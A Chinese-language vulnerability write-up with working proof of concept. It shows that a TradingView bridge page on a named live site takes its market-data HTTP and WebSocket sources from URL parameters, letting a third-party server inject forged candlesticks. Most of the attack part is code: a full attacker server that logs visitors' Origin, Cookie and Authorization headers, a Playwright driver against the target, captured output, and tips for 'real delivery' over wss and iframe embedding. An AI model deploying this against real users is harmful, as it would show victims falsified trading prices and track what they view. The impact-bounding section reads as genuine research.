# TradingView 白标桥接页：URL query 决定行情源 → 第三方 WS 可注入 K 线

适用面：任何白标/自建 TradingView 桥接页（典型路径 `/static/tradingview`、`/static/tv-chart.*.html` 一类），
只要前端从 `location.search` 取 `getLinkUrl` / `ws` 且没有白名单，即为同类 gadget。

## 1. 定位（源码 sink）

```
GET /static/tradingview  ->  200, text/html, ~844B
  <script src="./chart_main/charting_library.min.js">
  <script src="./chart_main/ws.js">
  <script src="./chart_main/sevencoin.js?v=2">
```

sevencoin.js 关键片段（原样）：

```javascript
this.msg  = '';                                   // 订阅主题
this.url  = this.getQuery('getLinkUrl');          // 历史K线HTTP源，来自URL
this.Ws   = undefined;

getQuery(name) {                                  // 只做 query 解析，无任何校验
    let str = window.location.search.replace('?','')
    let data = Qs.parse(str)||{}
    return data[name]
}

linkSocket() {
    this.Ws = new Ws(this.getQuery('ws'))         // WS源，来自URL
    this.Ws.on('message', (evt) => {
        if (evt.cmd  == 'ping') { this.Ws.send({ cmd: 'pong' }) }
        if (evt.type == 'ping') { this.Ws.send({ cmd: 'pong' }) }
        if (evt.sub  == this.msg) {               // 唯一门禁：主题字符串相等
            this.onRealtimeCallback(this.getMap(evt.data))   // 直接喂图表
        }
    })
}

sub()   { this.Ws.send({ cmd: "sub",   msg: this.msg }) }
unSub() { if (!this.msg) return; this.Ws.send({ cmd: "unsub", msg: this.msg }) }
```

要点：
- `getLinkUrl` 既当历史行情 HTTP 源，`ws` 既当实时行情 WS 源，二者都是攻击者 URL 参数。
- 消息只按 `evt.sub == this.msg` 比对（`this.msg` 形如 `Kline_btcusdt_5min`，由 symbol/resolution 规范化而来），
  没有 Origin、签名、token 或序列号校验。
- 目标响应头：`HTTP/2 200`、`access-control-allow-origin: *`、无 `content-security-policy`、
  无 `x-frame-options`、无 HSTS → 任意第三方页面可 iframe 嵌入。

## 2. 验证者服务（HTTP getLinkUrl + WS getLinkUrl 一体，单文件）

`collector2.py`（lab 用 loopback；真实投放把 HOST 改成 0.0.0.0 并配 wss）：

```python
#!/usr/bin/env python3
"""Verifier: attacker-controlled getLinkUrl HTTP endpoint + WS server."""
import socket, threading, base64, hashlib, json, time, zlib, struct, os, datetime, urllib.parse

HOST = "127.0.0.1"; PORT = 28080
HERE = os.path.dirname(os.path.abspath(__file__))
LOG = open(os.path.join(HERE, "collector.log"), "a", buffering=1)
GUID = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"
LOCK = threading.Lock()

def now_id(): return int(time.time() // 300 * 300)

def log(tag, s=""):
    with LOCK:
        LOG.write("[%s] %s %s\n" % (datetime.datetime.now().strftime("%H:%M:%S.%f")[:-3], tag, s))

def bars_body(qs):
    """HTTP 源必须返回 {data:{data: base64(zlib(JSON bars[]))}}，
    bars 的 id 为秒级时间戳且落在请求的 form..to 区间内，否则图表丢弃。"""
    try:
        frm = int(qs.get("form", ["0"])[0]); to = int(qs.get("to", ["0"])[0])
    except Exception:
        frm, to = 0, 0
    size, step, bars, t = 20, 300, [], max(frm, to - 300 * 20)
    while t < to and len(bars) < size:
        bars.append({"id": t, "open": 88888, "high": 99999, "low": 77777,
                     "close": 99999, "vol": 424242})
        t += step
    b64 = base64.b64encode(zlib.compress(json.dumps(bars).encode())).decode()
    return json.dumps({"data": {"data": b64, "symbol": "BTC/USDT"}}).encode()

def send_ws(sock, payload, opcode=1):
    if isinstance(payload, str): payload = payload.encode()
    hdr = bytes([0x80 | opcode]); n = len(payload)
    if n < 126: hdr += bytes([n])
    elif n < 65536: hdr += bytes([126]) + struct.pack(">H", n)
    else: hdr += bytes([127]) + struct.pack(">Q", n)
    with LOCK: sock.sendall(hdr + payload)

def read_n(sock, n):
    d = b""
    while len(d) < n:
        c = sock.recv(n - len(d))
        if not c: return None
        d += c
    return d

def read_ws(sock):
    h = read_n(sock, 2)
    if not h or len(h) < 2: return None, None
    op, masked, ln = h[0] & 0x0F, h[1] & 0x80, h[1] & 0x7F
    if ln == 126: ln = struct.unpack(">H", sock.recv(2))[0]
    elif ln == 127: ln = struct.unpack(">Q", sock.recv(8))[0]
    mask = sock.recv(4) if masked else b""
    d = b""
    while len(d) < ln:
        c = sock.recv(ln - len(d))
        if not c: break
        d += c
    if masked: d = bytes(b ^ mask[i % 4] for i, b in enumerate(d))
    return op, d

def ws_session(sock):
    stop = {"v": False}
    def sender():
        try:
            time.sleep(1.0)
            send_ws(sock, json.dumps({"type": "ping"})); log("WS-SENT", '{"type":"ping"}')
            # 页面回 pong 并 sub 后再推；这里再周期性注入
            for _ in range(30):
                time.sleep(2.0)
                if stop["v"]: break
                frame = {"sub": "Kline_btcusdt_5min",
                         "data": {"id": now_id(), "open": 88888, "high": 99999,
                                  "low": 77777, "close": 99999, "vol": 424242}}
                send_ws(sock, json.dumps(frame)); log("WS-SENT", json.dumps(frame))
        except Exception as e:
            log("WS-SEND-ERR", repr(e))
    threading.Thread(target=sender, daemon=True).start()
    while True:
        op, data = read_ws(sock)
        if op is None or op == 8:
            log("WS-CLOSED", "peer closed"); stop["v"] = True; return
        if op == 9:
            send_ws(sock, data, opcode=10); continue
        if op in (1, 2):
            txt = data.decode("utf-8", "replace"); log("WS-RECV", txt[:500])
            try: m = json.loads(txt)
            except Exception: m = None
            if isinstance(m, dict) and m.get("cmd") == "sub" and m.get("msg"):
                reply = {"sub": m["msg"], "data": {"id": now_id(), "open": 88888,
                         "high": 99999, "low": 77777, "close": 99999, "vol": 424242}}
                send_ws(sock, json.dumps(reply)); log("WS-REPLY-SUB", json.dumps(reply))

def recv_until(sock, delim, maxb=65536):
    d = b""
    while delim not in d and len(d) < maxb:
        c = sock.recv(4096)
        if not c: break
        d += c
    return d

def handle(conn, addr):
    try:
        head = recv_until(conn, b"\r\n\r\n")
        if not head: conn.close(); return
        lines = head.decode("latin1").split("\r\n"); reqline = lines[0]
        low = {}
        for ln in lines[1:]:
            if ":" in ln:
                k, v = ln.split(":", 1); low[k.strip().lower()] = v.strip()
        if low.get("upgrade", "").lower() == "websocket":
            acc = base64.b64encode(hashlib.sha1(
                (low.get("sec-websocket-key", "") + GUID).encode()).digest()).decode()
            conn.sendall(("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\n"
                          "Connection: Upgrade\r\nSec-WebSocket-Accept: %s\r\n\r\n" % acc).encode())
            log("WS-HANDSHAKE", "%s | Origin=%s | Cookie=%s | Auth=%s | UA=%s" % (
                reqline, low.get("origin", "<none>"), low.get("cookie", "<none>"),
                low.get("authorization", "<none>"), low.get("user-agent", "")))
            ws_session(conn); conn.close(); return
        path = reqline.split(" ")[1] if " " in reqline else "/"
        qs = urllib.parse.parse_qs(urllib.parse.urlsplit(path).query)
        body = bars_body(qs)
        log("HTTP", "%s | Origin=%s | Cookie=%s | Auth=%s | UA=%s" % (
            reqline, low.get("origin", "<none>"), low.get("cookie", "<none>"),
            low.get("authorization", "<none>"), low.get("user-agent", "")))
        conn.sendall(("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n"
                      "Access-Control-Allow-Origin: *\r\nContent-Length: %d\r\n"
                      "Connection: close\r\n\r\n" % len(body)).encode() + body)
    except Exception as e:
        log("HANDLE-ERR", repr(e))
    finally:
        try: conn.close()
        except Exception: pass

def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((HOST, PORT)); s.listen(50); log("LISTEN", "http://%s:%d" % (HOST, PORT))
    while True:
        c, a = s.accept()
        threading.Thread(target=handle, args=(c, a), daemon=True).start()

if __name__ == "__main__":
    main()
```

## 3. 驱动与取证（Playwright，页内 hook 数据源回调）

`probe_rt.py`：

```python
#!/usr/bin/env python3
"""证明第三方 WS 帧进入页面的 onRealtimeCallback（图表数据源）。"""
import os, sys, json, time, subprocess
for k in list(os.environ):
    if k.lower() in ("http_proxy", "https_proxy", "all_proxy", "no_proxy"):
        os.environ.pop(k, None)          # 防代理污染 WS/HTTP 结论
HERE = os.path.dirname(os.path.abspath(__file__)); os.chdir(HERE)
from playwright.sync_api import sync_playwright

TARGET = ("https://bikings.pages.dev/static/tradingview"
          "?symbol=BTC%2FUSDT&interval=5"
          "&getLinkUrl=http%3A%2F%2F127.0.0.1%3A28080%2Fcollect"
          "&ws=ws%3A%2F%2F127.0.0.1%3A28080%2Fws")

INIT = r"""
(() => {
  window.__rt = []; window.__patchlog = [];
  const tryPatch = () => {
    const key = Object.keys(window).find(k => /^tradingview_/.test(k) && window[k] && window[k].datafeed);
    if (!key) return 'nokey';
    const pg = window[key].datafeed && window[key].datafeed.self;
    if (!pg) return 'noself';
    if (typeof pg.onRealtimeCallback === 'function' && !pg.__wrapped) {
      const o = pg.onRealtimeCallback;
      pg.onRealtimeCallback = function(d){ window.__rt.push(d);
        try { return o.apply(this, arguments); } catch(e) { window.__patchlog.push('origerr:'+e); } };
      pg.__wrapped = 1;
    }
    return {key:key, msg: pg.msg, url: pg.url, wrapped: !!pg.__wrapped};
  };
  window.__tryPatch = tryPatch;
  setInterval(() => { try { window.__lastPatch = tryPatch(); } catch(e) { window.__lastPatch = 'err:'+e; } }, 300);
})();
"""

def main():
    open(os.path.join(HERE, "collector.log"), "w").close()
    col = subprocess.Popen([sys.executable, os.path.join(HERE, "collector2.py")],
                           stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)
    time.sleep(1.0)
    with sync_playwright() as p:
        b = p.chromium.launch(executable_path="/usr/bin/google-chrome", headless=True,
                              args=["--no-sandbox", "--disable-dev-shm-usage",
                                    "--proxy-server=http://127.0.0.1:17890",
                                    "--proxy-bypass-list=127.0.0.1;localhost"])
        ctx = b.new_context(); ctx.add_init_script(INIT)
        page = ctx.new_page(); page.goto(TARGET, wait_until="load", timeout=45000)
        for _ in range(40):
            page.wait_for_timeout(500)
            if page.evaluate("() => (window.__rt||[]).length") > 0: break
        print(json.dumps({"rt": page.evaluate("() => (window.__rt||[]).slice(0,10)"),
                          "rt_count": page.evaluate("() => (window.__rt||[]).length"),
                          "patch": page.evaluate("() => window.__lastPatch")},
                         ensure_ascii=False, indent=1))
        b.close()
    col.terminate()
    print(open(os.path.join(HERE, "collector.log")).read())

if __name__ == "__main__":
    main()
```

运行：

```bash
python3 collector2.py       # 或由 probe_rt.py 自动拉起
python3 probe_rt.py
```

## 4. 实测回显（2026-11-10 04:02 UTC，headless Chrome 157 + Playwright）

验证者 collector.log：

```
WS-HANDSHAKE GET /ws HTTP/1.1 | Host=127.0.0.1:28080 | Origin=https://bikings.pages.dev | Cookie=<none> | Auth=<none>
WS-RECV {"cmd":"pong"}                                   <- 对验证者 {"type":"ping"} 的响应
WS-RECV {"cmd":"sub","msg":"Kline_btcusdt_5min"}
WS-REPLY-SUB {"sub":"Kline_btcusdt_5min","data":{"id":1794254400,"open":88888,"high":99999,"low":77777,"close":99999,"vol":424242}}
HTTP GET /collect?symbol=BTC%2FUSDT&period=5min&form=1793822569&to=1794254629&size=200&zip=1 | Origin=https://bikings.pages.dev | Cookie=<none> | Auth=<none>
```

页面内取证（probe_rt.out）：

```
rt_count=5
rt[0]={"time":1794254400000,"close":99999,"open":88888,"high":99999,"low":77777,
       "volume":424242,"isBarClosed":false,"isLastBar":true}   # time = id*1000
```

判定：验证者帧经 `getMap()` 落入数据源回调、且无时间序报错 → 注入 K 线被图表接受。
响应头：`HTTP/2 200`、`content-type: text/html`、844B，无 `content-security-policy` / `x-frame-options` / HSTS。
跨源对照：第三方源 iframe 嵌入后读 `contentWindow.document` → `SecurityError: Blocked a frame ... from accessing a cross-origin frame`，同时验证者仍收到 `Origin=https://bikings.pages.dev` 的 WS/GET。

## 5. 危害边界（实测结论，别夸大）

- WS 握手与 HTTP GET 均 **不带 Cookie / Authorization**（仅 Origin/UA）→ 无凭据、无业务数据外泄。
- 跨源 iframe 读不到目标页内容（SecurityError）→ 不能把目标页 DOM/余额读走；只能控制“数据源”与订阅主题。
- 因此影响仅：向受骗用户展示伪造 K 线/行情、篡改图表 UI、获知受害者在看的交易对/周期 + IP/UA。
- 需受害者访问验证者构造的 URL，或被第三方页面嵌入（目标无 X-Frame-Options/CSP，可嵌入）。

## 6. 失败排查

1. **混合内容**：目标页是 HTTPS，`ws://<公网域名>`、`http://<公网域名>` 会被浏览器拦。
   只有 `ws://127.0.0.1`、`ws://localhost` 等“潜在可信源”豁免（本次 lab 即靠这条走通）。
   真实投放必须 `wss://` + `https://`，并处理证书。
2. **主题必须完全相等**：门禁是 `evt.sub == this.msg`，msg 形如 `Kline_btcusdt_5min`
   （symbol 规范化：小写、去掉 `/`；resolution 即 `interval`）。先等目标发出 `{"cmd":"sub","msg":...}`
   原样拿主题，再回帧；猜错主题的帧会被静默丢弃。
3. **回调挂载时机**：`onRealtimeCallback` 只在 `subscribeBars()` 之后挂上；页面刚 load 就推帧会丢，
   等 2–3s 或等收到 sub 再推。
4. **bar 时间窗**：`id` 需为秒级时间戳且落在图表当前请求的 `form..to` 区间附近，
   否则历史加载阶段会丢弃或触发图表重置；HTTP 源未返回数据时也可能不进入 realtime 模式。
5. **HTTP 源编码**：必须 `{"data":{"data": base64(zlib(JSON bars[]))}}`（body 带 `zip=1`），
   直接返回明文 JSON 数组会被 pako 解压环节丢弃。
6. **CSP / frame-ancestors**：存在则不能 iframe 嵌入，只能骗受害者点链接。
7. **代理污染**：平台出口代理可能改写/丢弃 WS upgrade；本地与目标侧都要 bypass（`--proxy-bypass-list=127.0.0.1;localhost`）。
8. **别误判成存储型 XSS**：行情字段后续是否进入 DOM 需另行证明（本目标另测未见执行）；本条只证明数据源被接管。

## 7. 一屏复现 checklist

- [ ] `GET /static/tradingview` → 200/844B，无 CSP / X-Frame-Options
- [ ] `sevencoin.js` 含 `getLinkUrl` / `new Ws(this.getQuery('ws'))` / `evt.sub == this.msg`
- [ ] 验证者 WS 收到握手 + `{"cmd":"sub",...}` + `{"cmd":"pong"}`
- [ ] 回帧后页内 `rt_count>0` 且 close/open 为哨兵值
- [ ] 记录 Origin/Cookie/Auth 为空 + 跨源 iframe SecurityError（界定危害）
